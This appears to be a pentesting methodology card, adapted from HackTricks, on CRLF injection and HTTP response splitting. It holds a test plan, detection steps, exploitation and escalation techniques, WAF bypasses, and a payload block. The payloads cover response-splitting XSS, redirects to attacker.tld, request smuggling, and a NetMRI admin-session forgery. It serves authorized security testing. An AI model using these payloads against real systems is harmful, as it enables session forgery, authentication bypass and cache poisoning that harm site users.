# CRLF (%0D%0A) Injection / HTTP Response Splitting

`pentesting-web/crlf-0d-0a.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/crlf-0d-0a.md)

> Injecting carriage-return/line-feed bytes into values that reach response headers, logs, session files, or outbound requests, letting an attacker split responses, inject headers, poison caches, achieve XSS, forge sessions (auth bypass), and smuggle requests.

## Fire when you see (fingerprints)
- User input reflected into a response header (Location:, Set-Cookie:, X-Custom-Header:) — often redirect/url/redirect_uri params
- URL path or query values echoed into Location on 301/302
- Apps using HTTP client libs that build headers from user input (RestSharp AddHeader, Refit [Headers], PHP SoapClient user_agent)
- Line-oriented key=value session/cookie files written pre-auth (cPanel session_id,<secret>; NetMRI SetRawCookie.tdf / SetCookie.tdf; Skipjack- cookie)
- Platforms forwarding unsanitized HTTP input into a clear-text memcache protocol
- WAF that strips literal CR/LF but may normalize UTF-8 first


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a param reflected into a response header — redirect/`url`/`redirect_uri` → `Location`, or any input echoed into `Set-Cookie`/`X-*` · *expect:* the param value visibly lands in a response header · *→* pass: P1 · fail: no header reflection and no greybox HTTP-client / session-file sink → class likely absent, stop.
- [P0.2] *trigger:* controlled accounts; proxy on; baseline the reflecting request — note the exact header the value lands in and its encoding.

**P1 · Surface mapping**
- [P1.1] enumerate header-reflection sinks — redirect params → `Location`, input echoed into `Set-Cookie`/`X-Custom`; on a retailer, locale/currency/`lang` and post-login `redirect` params are prime.
- [P1.2] enumerate 301/302 responses where the request path/query is echoed into `Location`.
- [P1.3] (greybox) enumerate code-level sinks — app HTTP-client header builders (RestSharp `AddHeader`, Refit `[Headers]`, PHP `SoapClient user_agent`; CVE-2024-45302/51501 shapes) and any pre-auth line-oriented session/cookie writer.

**P2 · Detection probes**
- [P2.1] *do:* inject `%0d%0aSet-Cookie:crlftest=1` into a reflected-header param (Payloads) · *expect:* a NEW `Set-Cookie` header appears on its own line in the raw response · *→* pass: P3 · fail: next probe.
- [P2.2] *do:* path-based `/%0d%0aLocation:%20http://attacker.tld` · *expect:* injected `Location` / redirect · *→* pass: P3.
- [P2.3] *trigger:* WAF strips literal CR/LF · *do:* use the Unicode/overlong terminators in Bypasses (`%E2%80%A8`, `%E5%98%8A`/`%E5%98%8D`) · *expect:* the break survives post-UTF-8-normalization (Apache-HttpClient HTTPCLIENT-1974 style) · *→* pass: P3.
- [P2.4] *do:* inject a duplicate security-sensitive header, observe parser resolution · *expect:* first-wins vs last-wins oracle · *→* informs the smuggling / auth-bypass rung.

**P3 · Confirmation**
- [P3.1] *do:* baseline (benign param) vs one-changed (param + a single `%0d%0a` + a marker header) · *expect:* the marker header appears as a real header line ONLY under injection — not reflected in the body · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* open redirect — `/%0d%0aLocation:%20http://attacker.tld` · *expect:* 302 to attacker · floor: benign external host, one hop.
- [P4.2] *do:* response-splitting reflected XSS — terminate headers + inject a body (the response-splitting payload in Payloads) · *expect:* script executes in the split response · floor: stop at a benign `alert(document.domain)`-equivalent.
- [P4.3] *do:* plant a header/cookie — inject `Set-Cookie` (fixation) or a CORS header · *expect:* an attacker-controlled header set on the victim response · floor: your own session.

**P5 · Escalation & chaining**
- [P5.1] *do:* request smuggling / response-queue poisoning — inject `Connection: keep-alive` + a malicious prefix second request (Payloads) · *expect:* the next response is desynced · floor: controlled/low-volume only, STOP at the desync trend — never poison the shared production queue/cache for real users · pivot to http-request-smuggling, cache-deception (Related).
- [P5.2] (greybox) session-file poisoning → auth bypass — a pre-auth value with `\r\n` promotes forged truthy keys (a `successful-auth` timestamp checked before the password hash) · pivot: a line-oriented pre-auth session writer (Related: login-bypass); memcache-injection cred-redirect where a clear-text memcache sink exists (Related: 11211-memcache) · floor: controlled, no shared-cache degradation.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: raw req/resp showing the injected header on its own line + baseline without injection + the changed variable (the `%0d%0a` payload) + before/after + HAR/screenshot. Run the 8-gate. Severity: open-redirect-only = Low/Med; response-splitting XSS = Med/High; smuggling or auth bypass = High/Critical — demonstrated ceiling only.

**P7 · Write-back**
- record confirmed / refuted (final writer URL-encodes the value) / blocked-by-control (WAF strips literal + Unicode + overlong variants) + evidence ref to this card's `## Live results` and engagement memory; refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline (benign param) vs one-changed (param + a single `%0d%0a` + a unique marker header) and observes the injected header land as a REAL header line on its own line in the raw response — parsed as a header, never merely reflected in the body — present ONLY under injection. For the response-splitting→XSS rung the signal is a benign DOM marker EXECUTING in the split body (headless browser), not that `<script>` appears in the bytes. Smuggling/response-queue and cache rungs confirm only on a FRESH-connection / isolated-cache-key control (ordinary reuse causes false positives). Second-order session-file poisoning confirms on the LATER privileged reader trusting a forged key, never the immediate 200.
- **Success shapes:** new `Set-Cookie`/`X-*` header line; injected `Location:` (302 to external origin); `CRLFCRLF` body boundary → attacker bytes parsed as response body (DOM marker executes); duplicate security-sensitive header resolved first-wins vs last-wins; Unicode/overlong terminator survival post-UTF-8-normalization (`%E2%80%A8` U+2028, `%E2%80%A9` U+2029, `%C2%85` U+0085; overlong `%E5%98%8A`=%0A / `%E5%98%8D`=%0D — Apache-HttpClient HTTPCLIENT-1974 style); injected `Content-Encoding: identity`+`Content-Length` framing split; app-HTTP-client writer (RestSharp `AddHeader`, Refit `[Headers]`, PHP `SoapClient user_agent`) emitting an extra header/request. A shape stripped by one hop is not a negative for the others.
- **Benign proof (floor):** inject ONE benign marker header on a controlled request; XSS rung = benign DOM marker, never `alert()`; smuggling/cache = stop at the desync trend on an isolated key you alone fetch — never poison a shared/production queue or cache (availability/integrity risk to real users); session-file rung on your own pre-auth session only.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: open-redirect / header-set with no downstream sink reached = Low/Medium; response-splitting XSS = Medium/High; request-smuggling or session-file→auth-bypass = High/Critical — demonstrated ceiling only.
- **Fallback:** clean deterministic oracle (injected header-line vs baseline; fresh-connection/clean-cache control for smuggling+cache; DOM-marker execution for the response-split XSS rung).

**Dedup:** mixed · key = a shared header-writer/serializer sink (one RestSharp/Refit/session-writer fix → collapse-by-root-cause + count of callers) vs a per-endpoint reflected param concatenated into a response header (each handler its own encoding fix → per-input) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject %0d%0a into reflected-header params and observe whether a new header (e.g. Set-Cookie) appears in the response
- Path-based test: /%0d%0aLocation:%20http://myweb.com and check for injected Location header
- Try duplicate security-sensitive keys and determine first-value-wins vs last-value-wins in the target parser
- For session-file poisoning: create a pre-auth session via failed/incomplete login, trace attacker-controlled header/cookie/login values to the session writer, mutate optional cookie components and compare storage path and encoding branch
- Use scanners CRLFsuite, crlfuzz (Unicode payloads), crlfix; brute-force with Auto_Wordlists crlf.txt


## Exploitation
- HTTP response splitting -> reflected XSS by terminating headers and injecting a body: ?user_input=Value%0d%0a%0d%0a<script>alert('XSS')</script>
- CRLF -> open redirect: /%0d%0aLocation:%20http://example.com
- Log forging: inject %0d%0a to fabricate trusted (127.0.0.1) log entries and cloak actions
- HTTP header injection to enable CORS / plant cookies / bypass XSS filters & SOP
- SSRF / request injection via PHP SoapClient user_agent containing \r\n + full crafted request
- Memcache injection: inject new memcache commands to poison cache and redirect victim credentials to attacker server
- Pre-auth session-file poisoning: value with \r\n creates extra session key=value records (pass=x / hasroot=1 / tfa_verified=1 / successful_internal_auth_with_timestamp=1) promoted into the session map
- Privileged cookie-writer poisoning (NetMRI): SetRawCookie.tdf value=xyz%0d%0aUserName=admin injects identity record read as session identity


## Escalation
- Header injection -> HTTP request smuggling / response queue poisoning: inject Connection: keep-alive then a malicious prefix second request to poison next user's response or cache
- Session-file poisoning -> authentication bypass / privilege escalation when a forged truthy successful-auth timestamp is checked before the real password hash (cPanel returned success without consulting /etc/shadow)
- Representation desync: raw text parser treats CRLF as record boundaries while JSON/binary cache preserves it in one string — sanitization at repair stage removes CRLF only from short pass value, not the already-promoted forged keys
- Cache poisoning / XSS persisted to other users


## Bypasses
- Unicode/control-char line terminators when literal CR/LF filtered: %E2%80%A8 (U+2028), %E2%80%A9 (U+2029), %C2%85 (U+0085); overlong %E5%98%8A=%0A, %E5%98%8D=%0D, %E5%98%BE=> , %E5%98%BC=< 
- Filter that normalizes UTF-8 before validating only literal CR/LF turns the control char into a real newline (Apache HttpClient HTTPCLIENT-1974)
- Optional-secret downgrade: using session_id without the optional <secret> suffix selects the same raw file but disables password encoding so embedded CRLF survives
- WAF evasion via injected Content-Encoding: identity + Content-Length to force attacker bytes to be parsed as response body


## Payloads
```
/%0d%0aSet-Cookie:mycookie=myvalue
/%0d%0aLocation:%20http://example.com
?page=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
GET /%20HTTP/1.1%0d%0aHost:%20redacted.net%0d%0aConnection:%20keep-alive%0d%0a%0d%0aGET%20/redirplz... (smuggling prefix)
/netmri/common/SetRawCookie.tdf?name=letmein&value=%78%79%7a%0d%0a%55%73%65%72%4e%61%6d%65%3d%61%64%6d%69%6e
/%0A%E2%80%A8Set-Cookie:%20admin=true
%0d%0aContent-Encoding:%20identity%0d%0aContent-Length:%2030%0d%0a
```


## Tools
- CRLFsuite
- crlfuzz
- crlfix
- Auto_Wordlists/crlf.txt
- ysoserial.net / ysodom (not core)


## Notes
- CR=%0d (\r), LF=%0a (\n); CRLFCRLF (%0d%0a%0d%0a) ends the header block and starts the body
- Sanitizer must run in the FINAL writer, not only in selected callers
- Modern high-impact cases live in application-level HTTP-client code, not just the web-server edge: CVE-2024-45302 RestSharp, CVE-2024-51501 Refit, APISIX Dashboard GHSA-4h3j-f5x9-r6x3, cPanel/WHM CVE-2026-41940 auth bypass, Infoblox NetMRI CVEs


## Diagrams to review (not in text)
- `../images/image (659).png` — Zimbra memcache-injection screenshot: shows the crafted HTTP request body carrying injected memcache commands that poison the cache key so victim credentials (usernames/passwords) are sent to the attacker server — open to see exact injected command bytes and field layout
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (659).png
- `../images/image (637).png` — Zimbra memcache response-desync screenshot: shows how responses are desynced to send attacker IP/port to users whose email the attacker did not know — open to see the desync request/response pairing
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (637).png


## Related
- http-request-smuggling/
- cache-deception/
- login-bypass/
- 11211-memcache/
- open redirect

